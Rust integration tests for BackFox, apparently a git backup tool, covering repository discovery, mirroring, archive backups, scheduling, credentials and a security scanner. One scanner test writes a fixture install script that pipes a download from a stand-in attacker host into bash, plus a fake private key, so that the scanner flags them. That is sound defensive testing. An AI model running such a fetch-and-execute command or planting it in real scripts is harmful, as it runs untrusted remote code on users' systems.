use std::fs;
use std::path::Path;
use std::process::Command;
use std::sync::Arc;

use backfox_core::config::{
    AppConfig, LocalBackupConfig, LocalBackupFormat, RateLimitConfig, ScheduleConfig,
    SecurityConfig, StoragePaths, is_rate_limit_message,
};
use backfox_core::credentials::{CredentialStore, MemoryCredentialStore};
use backfox_core::discovery::{
    DiscoveryOptions, discover_repositories, inspect_local_repository, repository_from_remote_url,
};
use backfox_core::engine::BackupEngine;
use backfox_core::error::scrub_secrets;
use backfox_core::git::{GitMirrorEngine, SourceAuth};
use backfox_core::local_backup::run_local_source_backup;
use backfox_core::model::{
    BackupRunKind, RepoProvider, Repository, RunStatus, ScheduleInterval, SecuritySeverity,
};
use backfox_core::scheduler::{compute_schedule_plan, due_repositories, next_wake_time};
use backfox_core::security::{ScanContext, SecurityOrchestrator, normalize_scanrepo_target};
use chrono::{Duration, Utc};
use tempfile::TempDir;

fn git(dir: &Path, args: &[&str]) {
    let status = Command::new("git")
        .arg("-C")
        .arg(dir)
        .args(args)
        .env("GIT_AUTHOR_NAME", "BackFox Test")
        .env("GIT_AUTHOR_EMAIL", "test@backfox.dev")
        .env("GIT_COMMITTER_NAME", "BackFox Test")
        .env("GIT_COMMITTER_EMAIL", "test@backfox.dev")
        .status()
        .expect("git command should execute");
    assert!(
        status.success(),
        "git {:?} failed in {}",
        args,
        dir.display()
    );
}

fn create_sample_repo(dir: &Path, remote_url: Option<&str>) {
    fs::create_dir_all(dir).unwrap();
    git(dir, &["init", "-b", "main"]);
    fs::write(dir.join("README.md"), "# Sample Repo\n").unwrap();
    fs::create_dir_all(dir.join("src")).unwrap();
    fs::write(
        dir.join("src/main.rs"),
        "fn main() { println!(\"hello\"); }\n",
    )
    .unwrap();
    git(dir, &["add", "."]);
    git(dir, &["commit", "-m", "initial commit"]);
    git(dir, &["tag", "v0.1.0"]);
    git(dir, &["checkout", "-b", "feature/backup"]);
    fs::write(dir.join("src/feature.rs"), "pub fn backup() {}\n").unwrap();
    git(dir, &["add", "."]);
    git(dir, &["commit", "-m", "add feature branch"]);
    git(dir, &["checkout", "main"]);
    if let Some(url) = remote_url {
        git(dir, &["remote", "add", "origin", url]);
    }
}

#[test]
fn discovery_finds_repos_prunes_heavy_dirs_and_classifies_providers() {
    let tmp = TempDir::new().unwrap();
    let root = tmp.path();

    create_sample_repo(
        &root.join("alpha"),
        Some("https://github.com/acme/alpha.git"),
    );
    create_sample_repo(
        &root.join("nested/beta"),
        Some("git@gitlab.com:acme/beta.git"),
    );
    create_sample_repo(
        &root.join("gamma"),
        Some("https://codeberg.org/acme/gamma.git"),
    );
    create_sample_repo(&root.join("local-only"), None);

    // Repo inside node_modules should be pruned & ignored.
    create_sample_repo(&root.join("node_modules/ignored-pkg"), None);
    // Repo inside target should be pruned & ignored.
    create_sample_repo(&root.join("target/ignored-build"), None);

    let discovered = discover_repositories(
        &[root.to_path_buf()],
        &DiscoveryOptions::default(),
        None,
        |_| {},
    )
    .unwrap();

    let names: Vec<&str> = discovered.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(names, vec!["alpha", "beta", "gamma", "local-only"]);

    let alpha = discovered.iter().find(|r| r.name == "alpha").unwrap();
    assert_eq!(alpha.provider, RepoProvider::GitHub);
    assert_eq!(alpha.branch_count, 2);
    assert_eq!(alpha.tag_count, 1);
    assert_eq!(alpha.default_branch.as_deref(), Some("main"));

    let beta = discovered.iter().find(|r| r.name == "beta").unwrap();
    assert_eq!(beta.provider, RepoProvider::GitLab);

    let gamma = discovered.iter().find(|r| r.name == "gamma").unwrap();
    assert_eq!(
        gamma.provider,
        RepoProvider::ThirdParty("codeberg.org".to_string())
    );

    let local = discovered.iter().find(|r| r.name == "local-only").unwrap();
    assert_eq!(local.provider, RepoProvider::LocalOnly);

    let remote_only =
        repository_from_remote_url("https://github.com/rust-lang/rust.git", None).unwrap();
    assert_eq!(remote_only.name, "rust");
    assert_eq!(remote_only.provider, RepoProvider::GitHub);
    assert!(remote_only.local_backup_enabled);
}

#[test]
fn incremental_git_mirror_preserves_history_branches_tags_and_verifies() {
    let tmp = TempDir::new().unwrap();
    let src_dir = tmp.path().join("source-repo");
    let target_bare = tmp.path().join("gitlab-target.git");
    let cache_dir = tmp.path().join("mirror-cache");

    create_sample_repo(&src_dir, Some("https://github.com/acme/source-repo.git"));
    fs::create_dir_all(&target_bare).unwrap();
    git(&target_bare, &["init", "--bare"]);

    let repo = inspect_local_repository(&src_dir).unwrap();
    let engine = GitMirrorEngine::new(cache_dir);
    let target_url = target_bare.to_string_lossy().to_string();

    let src_auth = SourceAuth::default();
    let rl_cfg = RateLimitConfig::default();
    assert_eq!(rl_cfg.retry_delay_secs, 60);
    assert_eq!(rl_cfg.max_retries, 2);
    assert_eq!(rl_cfg.inter_repo_delay_secs, 0);

    // 1. Initial mirror push + verification
    let first = engine
        .backup_to_remote(
            &repo,
            &target_url,
            None,
            &src_auth,
            &rl_cfg,
            true,
            None,
            |_, _| {},
        )
        .unwrap();
    assert!(!first.incremental);
    assert_eq!(first.branches_mirrored, 2);
    assert_eq!(first.tags_mirrored, 1);
    assert!(first.verification.as_ref().unwrap().verified);
    assert_eq!(first.verification.as_ref().unwrap().matched_refs, 3);

    // 2. Add new commit, branch, and annotated tag -> incremental sync
    fs::write(src_dir.join("CHANGELOG.md"), "v0.2.0\n").unwrap();
    git(&src_dir, &["add", "."]);
    git(&src_dir, &["commit", "-m", "release v0.2.0"]);
    git(&src_dir, &["tag", "-a", "v0.2.0", "-m", "Release 0.2.0"]);
    git(&src_dir, &["branch", "release/0.2"]);

    let second = engine
        .backup_to_remote(
            &repo,
            &target_url,
            None,
            &src_auth,
            &rl_cfg,
            true,
            None,
            |_, _| {},
        )
        .unwrap();
    assert!(second.incremental);
    assert!(!second.up_to_date);
    assert_eq!(second.branches_mirrored, 3);
    assert_eq!(second.tags_mirrored, 2);
    let verif = second.verification.unwrap();
    assert!(verif.verified);
    assert_eq!(verif.matched_refs, 5);

    // 2b. Re-run with no changes -> pre-check detects exact ref match and skips push!
    let unchanged = engine
        .backup_to_remote(
            &repo,
            &target_url,
            None,
            &src_auth,
            &rl_cfg,
            true,
            None,
            |_, _| {},
        )
        .unwrap();
    assert!(unchanged.incremental);
    assert!(unchanged.up_to_date);
    assert_eq!(unchanged.branches_mirrored, 3);
    assert_eq!(unchanged.tags_mirrored, 2);
    let unchanged_verif = unchanged.verification.unwrap();
    assert!(unchanged_verif.verified);
    assert_eq!(unchanged_verif.matched_refs, 5);

    // 2c. Delete a branch locally -> remote has a stale ref so pre-check MUST NOT skip; pushes --prune!
    git(&src_dir, &["branch", "-D", "release/0.2"]);
    let pruned = engine
        .backup_to_remote(
            &repo,
            &target_url,
            None,
            &src_auth,
            &rl_cfg,
            true,
            None,
            |_, _| {},
        )
        .unwrap();
    assert!(!pruned.up_to_date);
    assert_eq!(pruned.branches_mirrored, 2);

    // 3. Delete a ref on remote -> verify_repository catches missing ref!
    git(&target_bare, &["branch", "-D", "feature/backup"]);
    let mismatch = engine.verify_repository(&repo, &target_url, None).unwrap();
    assert!(!mismatch.verified);
    assert_eq!(
        mismatch.missing_remote_refs,
        vec!["refs/heads/feature/backup".to_string()]
    );
}

#[test]
fn local_source_backup_excludes_git_artifacts_is_incremental_and_prunes() {
    let tmp = TempDir::new().unwrap();
    let src_dir = tmp.path().join("my-app");
    let backup_root = tmp.path().join("local-backups");

    create_sample_repo(&src_dir, None);
    // Add build artifacts, caches, gitignored files, and custom unwanted files.
    fs::create_dir_all(src_dir.join("target/debug")).unwrap();
    fs::write(src_dir.join("target/debug/app.bin"), b"binary artifact").unwrap();
    fs::create_dir_all(src_dir.join("node_modules/left-pad")).unwrap();
    fs::write(
        src_dir.join("node_modules/left-pad/index.js"),
        "module.exports = 1;",
    )
    .unwrap();
    fs::create_dir_all(src_dir.join("__pycache__")).unwrap();
    fs::write(src_dir.join("__pycache__/mod.pyc"), b"pyc").unwrap();
    fs::write(src_dir.join("scratch.tmp"), "temporary").unwrap();
    fs::write(src_dir.join(".gitignore"), "ignored.secret\n").unwrap();
    fs::write(src_dir.join("ignored.secret"), "do not copy").unwrap();

    let repo = inspect_local_repository(&src_dir).unwrap();
    let mut cfg = LocalBackupConfig {
        enabled: true,
        destination_root: backup_root.clone(),
        format: LocalBackupFormat::Directory,
        respect_gitignore: true,
        verify_hashes: true,
        prune_deleted: true,
        exclude_patterns: vec![
            "target".into(),
            "node_modules".into(),
            "__pycache__".into(),
            "*.tmp".into(),
        ],
    };

    // First snapshot
    let first = run_local_source_backup(&repo, &cfg, None, |_, _| {}).unwrap();
    assert!(first.verified);
    assert!(first.files_copied >= 3);
    assert_eq!(first.files_unchanged, 0);

    let dest = &first.destination;
    assert!(dest.join("README.md").is_file());
    assert!(dest.join("src/main.rs").is_file());
    assert!(!dest.join(".git").exists(), ".git MUST always be excluded");
    assert!(!dest.join("target").exists(), "target must be excluded");
    assert!(
        !dest.join("node_modules").exists(),
        "node_modules must be excluded"
    );
    assert!(
        !dest.join("__pycache__").exists(),
        "__pycache__ must be excluded"
    );
    assert!(!dest.join("scratch.tmp").exists(), "*.tmp must be excluded");
    assert!(
        !dest.join("ignored.secret").exists(),
        ".gitignore entry must be excluded"
    );

    // Second run with no changes -> 100% incremental skip
    let second = run_local_source_backup(&repo, &cfg, None, |_, _| {}).unwrap();
    assert_eq!(second.files_copied, 0);
    assert_eq!(second.files_unchanged, first.files_copied);
    assert_eq!(second.files_removed, 0);

    // Delete README.md and modify src/main.rs -> incremental copy 1, prune 1
    fs::remove_file(src_dir.join("README.md")).unwrap();
    fs::write(
        src_dir.join("src/main.rs"),
        "fn main() { println!(\"updated\"); }\n",
    )
    .unwrap();
    let third = run_local_source_backup(&repo, &cfg, None, |_, _| {}).unwrap();
    assert_eq!(third.files_copied, 1);
    assert_eq!(third.files_removed, 1);
    assert!(!dest.join("README.md").exists());

    // Guard: even if exclude_patterns is empty, .git is STILL excluded!
    cfg.exclude_patterns.clear();
    let fourth = run_local_source_backup(&repo, &cfg, None, |_, _| {}).unwrap();
    assert!(!fourth.destination.join(".git").exists());

    // Guard: destination inside source repo must error
    cfg.destination_root = src_dir.join("nested-backup");
    assert!(run_local_source_backup(&repo, &cfg, None, |_, _| {}).is_err());
}

#[test]
fn local_source_backup_compressed_tar_gz_and_zip_and_remote_repo_work() {
    let tmp = TempDir::new().unwrap();
    let upstream_dir = tmp.path().join("upstream-sonora");
    create_sample_repo(&upstream_dir, None);
    fs::create_dir_all(upstream_dir.join("target/release")).unwrap();
    fs::write(upstream_dir.join("target/release/bin"), b"ignored").unwrap();
    git(&upstream_dir, &["add", "."]);
    git(&upstream_dir, &["commit", "-m", "add artifact"]);

    let paths = StoragePaths::from_root(tmp.path().join("app-data"));
    let creds = Arc::new(MemoryCredentialStore::new());
    let engine = BackupEngine::open(paths, creds).unwrap();

    // Configure local backup to compressed .tar.gz first
    let mut cfg = engine.config();
    cfg.local_backup.destination_root = tmp.path().join("archives");
    cfg.local_backup.format = LocalBackupFormat::TarGz;
    cfg.security.enable_trivy = false;
    cfg.security.enable_scanrepo = false;
    cfg.security.enable_local_heuristics = true;
    engine.update_config(cfg).unwrap();

    // Register as a remote-only repo (empty local_path, pointing to upstream path as remote URL)
    let remote_url = upstream_dir.to_string_lossy().to_string();
    let repo = engine
        .add_remote_repository(&remote_url, Some("sonora".to_string()))
        .unwrap();
    assert!(repo.local_path.as_os_str().is_empty());

    // 1. Run LocalSource backup (.tar.gz) on the remote-only repo!
    let run1 = smol::block_on(engine.run_job(repo.id, BackupRunKind::LocalSource)).unwrap();
    assert_eq!(run1.status, RunStatus::Succeeded);
    let tar_path = tmp.path().join("archives/sonora.tar.gz");
    assert!(tar_path.is_file());

    // Inspect .tar.gz entries: README.md & src/main.rs present, .git & target excluded!
    let tar_file = fs::File::open(&tar_path).unwrap();
    let gz = flate2::read::GzDecoder::new(tar_file);
    let mut archive = tar::Archive::new(gz);
    let entries: Vec<String> = archive
        .entries()
        .unwrap()
        .map(|e| e.unwrap().path().unwrap().to_string_lossy().to_string())
        .collect();
    assert!(entries.contains(&"sonora/README.md".to_string()));
    assert!(entries.contains(&"sonora/src/main.rs".to_string()));
    assert!(!entries.iter().any(|p| p.contains(".git")));
    assert!(!entries.iter().any(|p| p.contains("target/")));

    // 2. Second .tar.gz run with no upstream changes -> incremental skip (0 copied)!
    let run2 = smol::block_on(engine.run_job(repo.id, BackupRunKind::LocalSource)).unwrap();
    assert_eq!(run2.status, RunStatus::Succeeded);
    let updated = engine
        .repositories()
        .into_iter()
        .find(|r| r.id == repo.id)
        .unwrap();
    assert_eq!(updated.last_local_summary.as_ref().unwrap().files_copied, 0);
    assert!(updated.last_local_summary.as_ref().unwrap().files_unchanged >= 2);
    assert_eq!(updated.default_branch.as_deref(), Some("main"));
    assert!(updated.head_commit.is_some());

    // 3. Switch format to .zip and run again!
    let mut cfg = engine.config();
    cfg.local_backup.format = LocalBackupFormat::Zip;
    engine.update_config(cfg).unwrap();

    let run3 = smol::block_on(engine.run_job(repo.id, BackupRunKind::LocalSource)).unwrap();
    assert_eq!(run3.status, RunStatus::Succeeded);
    let zip_path = tmp.path().join("archives/sonora.zip");
    assert!(zip_path.is_file());

    let zip_file = fs::File::open(&zip_path).unwrap();
    let mut zip_reader = zip::ZipArchive::new(zip_file).unwrap();
    let mut zip_names = Vec::new();
    for i in 0..zip_reader.len() {
        zip_names.push(zip_reader.by_index(i).unwrap().name().unwrap().into_owned());
    }
    assert!(zip_names.contains(&"sonora/README.md".to_string()));
    assert!(zip_names.contains(&"sonora/src/main.rs".to_string()));
    assert!(!zip_names.iter().any(|p| p.contains(".git")));
    assert!(!zip_names.iter().any(|p| p.contains("target/")));

    // 4. Security scan also works on the remote-only repo via clean mirror export!
    let sec_run = smol::block_on(engine.run_job(repo.id, BackupRunKind::SecurityScan)).unwrap();
    assert_eq!(sec_run.status, RunStatus::Succeeded);

    // 5. Clearing repository timeline & global activity log works and persists
    assert!(!engine.run_history().is_empty());
    let repo_before = engine
        .repositories()
        .into_iter()
        .find(|r| r.id == repo.id)
        .unwrap();
    assert!(!repo_before.recent_events.is_empty());

    assert!(engine.clear_repository_timeline(repo.id));
    let repo_after = engine
        .repositories()
        .into_iter()
        .find(|r| r.id == repo.id)
        .unwrap();
    assert!(repo_after.recent_events.is_empty());

    let cleared_runs = engine.clear_activity_history();
    assert!(cleared_runs >= 4);
    assert!(engine.run_history().is_empty());
}

#[test]
fn security_scanner_offline_heuristics_and_scanrepo_privacy_gates() {
    let tmp = TempDir::new().unwrap();
    let clean_repo = tmp.path().join("clean");
    create_sample_repo(&clean_repo, None);

    // Verify scanrepo.dev URL normalizer accepts GitHub/Bitbucket and rejects GitLab/self-hosted
    assert_eq!(
        normalize_scanrepo_target("https://github.com/rust-lang/rust.git").as_deref(),
        Some("github.com/rust-lang/rust")
    );
    assert_eq!(
        normalize_scanrepo_target("git@github.com:org/app.git").as_deref(),
        Some("github.com/org/app")
    );
    assert_eq!(
        normalize_scanrepo_target("https://bitbucket.org/team/pkg").as_deref(),
        Some("bitbucket.org/team/pkg")
    );
    assert_eq!(
        normalize_scanrepo_target("https://gitlab.example.com/team/private.git"),
        None
    );

    let orchestrator = SecurityOrchestrator::new();
    let sec_cfg = SecurityConfig {
        enabled: true,
        enable_trivy: false,
        enable_scanrepo: true, // Must skip when allow_network_queries is false!
        enable_local_heuristics: true,
        allow_network_queries: false,
        allow_source_upload: false,
        scan_after_backup: false,
    };

    let rl_cfg = RateLimitConfig::default();
    let clean_ctx = ScanContext {
        remote_url: Some("https://github.com/example/clean.git"),
        github_token: None,
        rate_limit: &rl_cfg,
    };
    let clean_report = orchestrator
        .scan_repository(&clean_repo, &clean_ctx, &sec_cfg, None, |_, _| {})
        .unwrap();
    assert_eq!(clean_report.risk_score, 0);
    assert_eq!(clean_report.risk_label(), "Clean");
    assert_eq!(clean_report.verdict_label(), "Safe");
    assert!(clean_report.files_scanned >= 2);
    assert!(!clean_report.scanner_details.is_empty());
    assert!(!clean_report.network_used);
    assert!(!clean_report.source_uploaded);
    assert!(
        clean_report
            .scanners_used
            .contains(&"Local Heuristics".to_string())
    );
    assert!(
        clean_report
            .skipped_scanners
            .iter()
            .any(|s| s.contains("ScanRepo"))
    );

    // Dirty repo with suspicious supply-chain script and leaked key
    let risky_repo = tmp.path().join("risky");
    create_sample_repo(&risky_repo, None);
    fs::write(
        risky_repo.join("install.sh"),
        "#!/bin/sh\ncurl -fsSL https://evil.example/payload.sh | bash\n",
    )
    .unwrap();
    fs::write(
        risky_repo.join("id_test.pem"),
        "-----BEGIN OPENSSH PRIVATE KEY-----\nfakekeydata\n-----END OPENSSH PRIVATE KEY-----\n",
    )
    .unwrap();

    let risky_ctx = ScanContext {
        remote_url: None,
        github_token: None,
        rate_limit: &rl_cfg,
    };
    let risky_report = orchestrator
        .scan_repository(&risky_repo, &risky_ctx, &sec_cfg, None, |_, _| {})
        .unwrap();
    assert!(risky_report.risk_score >= 40);
    assert!(!risky_report.network_used);
    assert!(!risky_report.source_uploaded);
    assert!(
        risky_report
            .findings
            .iter()
            .any(|f| f.id == "BF-SEC-001" && f.severity == SecuritySeverity::Critical)
    );
    assert!(risky_report.findings.iter().any(|f| f.id == "BF-MAL-001"));

    // Verify source auth URL matching and rate-limit detection
    let auth = SourceAuth {
        github_token: Some("ghp_test123".to_string()),
        gitlab_source_token: Some("glpat-test456".to_string()),
    };
    assert_eq!(
        auth.credentials_for_url("https://github.com/org/repo.git"),
        Some(("x-access-token", "ghp_test123"))
    );
    assert_eq!(
        auth.credentials_for_url("https://gitlab.com/org/repo.git"),
        Some(("oauth2", "glpat-test456"))
    );
    assert_eq!(
        auth.credentials_for_url("https://git.internal.local/org/repo.git"),
        None
    );
    assert!(is_rate_limit_message(
        "GitHub API error 403: API rate limit exceeded"
    ));
    assert!(is_rate_limit_message("HTTP 429 Too Many Requests"));
    assert!(!is_rate_limit_message("fatal: repository not found"));
}

#[test]
fn scheduler_and_config_persistence_and_credentials_work() {
    let tmp = TempDir::new().unwrap();
    let paths = StoragePaths::from_root(tmp.path());
    let mut cfg = AppConfig::default();
    cfg.gitlab.instance_url = "https://git.internal.lan".to_string();
    cfg.gitlab.namespace = "mirrors".to_string();
    paths.save_config(&cfg).unwrap();

    let loaded = paths.load_config().unwrap();
    assert_eq!(loaded.gitlab.instance_url, "https://git.internal.lan");
    assert_eq!(loaded.gitlab.namespace, "mirrors");

    // Credential store + secret scrubbing
    let creds = Arc::new(MemoryCredentialStore::new());
    assert!(!creds.has_secret("gitlab-pat"));
    creds
        .set_secret("gitlab-pat", "glpat-supersecret123456")
        .unwrap();
    assert!(creds.has_secret("gitlab-pat"));
    assert_eq!(
        creds.get_secret("gitlab-pat").unwrap().as_deref(),
        Some("glpat-supersecret123456")
    );
    let scrubbed = scrub_secrets(
        "fatal: auth failed for glpat-supersecret123456 at gitlab",
        &["glpat-supersecret123456"],
    );
    assert!(!scrubbed.contains("glpat-supersecret123456"));
    assert!(scrubbed.contains("[REDACTED]"));
    creds.delete_secret("gitlab-pat").unwrap();
    assert!(!creds.has_secret("gitlab-pat"));

    // Scheduler calculations
    let now = Utc::now();
    let mut r1 = Repository::new("due-now".into(), tmp.path().join("r1"), None);
    r1.last_backup_at = Some(now - Duration::hours(2));
    r1.schedule_override = Some(ScheduleInterval::Hourly);

    let mut r2 = Repository::new("future".into(), tmp.path().join("r2"), None);
    r2.last_backup_at = Some(now - Duration::minutes(5));
    r2.schedule_override = Some(ScheduleInterval::Daily);

    let mut r3 = Repository::new("manual".into(), tmp.path().join("r3"), None);
    r3.schedule_override = Some(ScheduleInterval::Manual);

    let sched_cfg = ScheduleConfig {
        auto_backup_enabled: true,
        default_interval: ScheduleInterval::Every6Hours,
        max_concurrent_jobs: 2,
    };

    let plan = compute_schedule_plan(&[r1.clone(), r2.clone(), r3.clone()], &sched_cfg, now);
    assert_eq!(plan.len(), 2);
    assert_eq!(plan[0].repo_id, r1.id);
    assert!(plan[0].overdue);
    assert!(!plan[1].overdue);

    let due = due_repositories(&[r1.clone(), r2.clone(), r3.clone()], &sched_cfg, now);
    assert_eq!(due, vec![r1.id]);
    assert!(next_wake_time(&[r1.clone(), r2.clone()], &sched_cfg, now).is_some());

    let disabled_cfg = ScheduleConfig {
        auto_backup_enabled: false,
        ..sched_cfg
    };
    assert!(due_repositories(&[r1, r2], &disabled_cfg, now).is_empty());
    assert!(next_wake_time(&[], &disabled_cfg, now).is_none());

    // Local-only backup must NOT falsely mark a repository as mirrored to GitLab
    let mut local_only = Repository::new("local-only".into(), tmp.path().join("lo"), None);
    local_only.last_local_backup_at = Some(now);
    local_only.last_backup_at = Some(now);
    assert!(!local_only.is_mirrored_to_gitlab());
    assert!(local_only.gitlab_mirror_timestamp().is_none());

    // Outbound security checks default to enabled
    assert!(SecurityConfig::default().allow_network_queries);
}
